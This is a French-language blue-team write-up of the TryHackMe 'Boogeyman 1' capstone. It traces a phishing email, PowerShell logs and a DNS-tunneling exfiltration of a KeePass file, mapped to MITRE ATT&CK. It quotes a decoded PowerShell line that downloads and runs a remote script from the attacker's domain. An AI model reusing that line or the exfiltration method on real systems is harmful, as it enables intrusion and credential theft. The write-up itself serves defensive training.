# Boogeyman 1 — SOC Level 1 Capstone (TryHackMe)

**Catégorie :** Blue Team / SOC / DFIR & Threat Hunting  
**Date de complétion :** 11/12/2026  
**Lien :** https://tryhackme.com/room/boogeyman1t  
**Parcours :** [SOC Level 1](https://tryhackme.com/path/outline/soclevel1)

---

## 🎯 Objectif de la room

**Boogeyman 1** est le second capstone du parcours SOC Level 1, aux côtés de **Tempest**. Il simule une **investigation DFIR complète** sur une employée du service finance de **Quick Logistics LLC**, `Julianne Westcott`, ciblée par un groupe de menace émergent nommé **Boogeyman**. Trois artefacts sont fournis : `dump.eml` (email de phishing), `powershell.json` (logs PowerShell de la station de Julianne) et `capture.pcapng` (capture réseau). L'objectif est de **reconstruire la chaîne d'attaque de bout en bout** — de l'email de phishing jusqu'à l'exfiltration d'une base KeePass via DNS — en corrélant les trois sources et en produisant un récit exploitable. C'est l'exercice le plus complet du parcours en matière de **phishing → exécution → découverte → collection → exfiltration**.

---

## 🧠 Ce que j'ai appris

### Le scénario et les artefacts

Julianne, employée finance chez Quick Logistics, reçoit un email de suivi concernant une **facture impayée** de leur partenaire **B Packaging Inc.**. La pièce jointe est un fichier ZIP protégé par mot de passe contenant un **raccourci LNK** malveillant. L'exécution du LNK déclenche un payload PowerShell encodé qui établit un C2, télécharge des outils de découverte, collecte une base KeePass et l'exfiltre via **DNS tunneling**.

| Artefact | Contenu | Outil principal |
|---|---|---|
| `dump.eml` | Email de phishing avec pièce jointe ZIP chiffrée | Thunderbird |
| `powershell.json` | Logs PowerShell (Event ID 4104) de la station | `jq`, `grep` |
| `capture.pcapng` | Trafic réseau de la station | Wireshark, `tshark` |

### Task 2 — Analyse de l'email (phishing)

L'analyse de l'email dans Thunderbird révèle :

- **Expéditeur** : `agriffin@bpakcaging.xyz` — domaine typosquatté ou frauduleux.
- **Victime** : `julianne.westcott@hotmail.com`.
- **Service de relais tiers** : **`elasticemail`** — identifié via le champ `DKIM-Signature` (`d=elasticemail.com`). L'attaquant a utilisé un service d'emailing légitime pour contourner les filtres anti-spam.
- **Pièce jointe** : `Invoice_20230103.zip`, protégée par le mot de passe **`Invoice2023!`** (trouvé dans le corps de l'email).
- **Contenu de l'archive** : un fichier **`Invoice_20230103.lnk`** — un raccourci Windows, pas un document.

L'outil **`lnkparse`** (LNKParse3) révèle que le LNK exécute une commande PowerShell avec un argument **`-enc`** suivi d'un blob **Base64**. Le décodage (CyberChef) donne :

```powershell
iex (new-object net.webclient).downloadstring('http://files.bpakcaging.xyz/update')
Ce payload de stage 2 télécharge et exécute un script depuis files.bpakcaging.xyz.

Task 3 — Analyse endpoint (PowerShell logs)
Les logs PowerShell (powershell.json) sont parsés avec jq. L'analyse révèle :

Domaines de l'attaquant : cdn.bpakcaging.xyz (C2) et files.bpakcaging.xyz (hébergement de fichiers), à ordonner alphabétiquement.

Outil de découverte téléchargé : Seatbelt.exe — un outil d'énumération de sécurité qui collecte des informations sur le système, les utilisateurs, les privilèges et les configurations.

Base de données accédée : l'attaquant utilise sq3.exe (SQLite) pour lire le fichier plum.sqlite de Microsoft Sticky Notes, situé dans :

text
C:\Users\j.westcott\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite
Fichier exfiltré : protected_data.kdbx — une base de données KeePass (gestionnaire de mots de passe).

Task 4 — Analyse réseau (exfiltration DNS)
La capture capture.pcapng est filtrée avec tshark :

bash
tshark -r capture.pcapng -Y dns -T fields -e dns.qry.name | grep bpakcaging.xyz
L'attaquant a utilisé DNS tunneling pour exfiltrer la base KeePass :

Les données binaires du fichier .kdbx sont converties en hexadécimal et envoyées comme sous-domaines de bpakcaging.xyz.

Les requêtes DNS sont nombreuses, avec des labels longs et encodés, caractéristiques d'une exfiltration furtive qui contourne les filtres réseau classiques.

Le contenu exfiltré peut être reconstitué en extrayant et décodant les sous-domaines DNS.

La chaîne d'attaque complète
Phase	Technique	MITRE ATT&CK
Initial Access	Email de phishing avec pièce jointe LNK malveillante	T1566.001 (Spearphishing Attachment)
Execution	LNK → PowerShell encodé Base64 → IEX DownloadString	T1204.002, T1059.001
Command & Control	cdn.bpakcaging.xyz (HTTP)	T1071.001
Discovery	Seatbelt.exe pour l'énumération système	T1082, T1087, T1069
Collection	Lecture de plum.sqlite (Sticky Notes) via sq3.exe	T1005 (Data from Local System)
Credential Access	Ciblage d'une base KeePass (protected_data.kdbx)	T1555 (Credentials from Password Stores)
Exfiltration	DNS tunneling avec encodage hexadécimal	T1048.003 (Exfiltration Over Unencrypted Non-C2 Protocol)
La logique de l'attaquant
Le groupe Boogeyman cible le secteur logistique et utilise une chaîne multi-étages pour maximiser ses chances :

Un email crédible (facture impayée) avec une pièce jointe qui semble être un document mais qui est un LNK — un format souvent négligé par les utilisateurs.

Un service d'emailing légitime (ElasticEmail) pour contourner les filtres anti-spam.

Un payload PowerShell encodé pour échapper à la détection statique.

Des outils LOLBin / dual-use (Seatbelt, sq3) pour la découverte et la collecte, sans déposer de malware évident.

Une exfiltration DNS pour sortir les données sans être bloqué par un proxy HTTP.

Chaque étape est conçue pour être furtive et plausible : rien ne ressemble à un malware classique, et chaque outil utilisé est légitime en soi.

🛠️ Ce que j'ai manipulé
Thunderbird : ouverture de dump.eml, lecture des en-têtes complets (View → Message Source), extraction de la pièce jointe ZIP et du mot de passe dans le corps.

LNKParse3 (lnkparse) : analyse du fichier Invoice_20230103.lnk pour extraire les arguments de ligne de commande, notamment le payload Base64 passé à -enc.

CyberChef : décodage Base64 du payload PowerShell pour révéler l'URL de téléchargement (files.bpakcaging.xyz/update).

jq : parsing de powershell.json pour extraire les commandes exécutées, les domaines contactés et les fichiers accédés.

grep / sed / awk : filtrage des logs PowerShell pour isoler les événements pertinents.

Wireshark / tshark : analyse de capture.pcapng avec le filtre dns et extraction du champ dns.qry.name pour identifier les sous-domaines exfiltrés.

Extraction d'IOC :

Domaines : bpakcaging.xyz, files.bpakcaging.xyz, cdn.bpakcaging.xyz

Hash / nom de fichier : protected_data.kdbx, Invoice_20230103.lnk

Outils : Seatbelt.exe, sq3.exe

Fichier cible : plum.sqlite (Microsoft Sticky Notes)

📌 Ce que ça m'apporte pour un SOC
Investigation DFIR multi-source de bout en bout : je sais corréler un email, des logs PowerShell et une capture réseau pour reconstruire une chaîne d'attaque complète, du phishing initial à l'exfiltration — la compétence la plus proche d'une mission réelle de L2/IR.

Analyse de phishing avancée : je ne me limite pas à l'expéditeur et au sujet ; j'extrais le service de relais via DKIM-Signature, je reconstruis une pièce jointe chiffrée et j'analyse un LNK avec lnkparse pour trouver le payload encodé.

Lecture de logs PowerShell : je sais parser du JSON avec jq, extraire les commandes (IEX DownloadString, Seatbelt, sq3) et identifier les fichiers ciblés — une compétence directement réutilisable pour détecter des attaques fileless.

Détection d'exfiltration DNS : je reconnais les signatures d'un DNS tunneling (labels longs, encodage hexadécimal, volume de requêtes vers un domaine unique) et je sais utiliser tshark pour les isoler.

Compréhension de la chaîne d'attaque Boogeyman : je peux citer les techniques MITRE ATT&CK utilisées (T1566.001, T1059.001, T1071.001, T1005, T1048.003) et expliquer pourquoi chaque étape est furtive.

Maîtrise de l'outillage DFIR : Thunderbird, LNKParse3, jq, grep, Wireshark, tshark, CyberChef — je sais quel outil utiliser à chaque étape de l'investigation.

Détection de ciblage credential : je comprends pourquoi une base KeePass (protected_data.kdbx) est une cible de choix et je peux argumenter une escalation L2 pour réinitialiser les credentials stockés.

✅ Statut
☑ Room terminée
☑ Write-up publié
text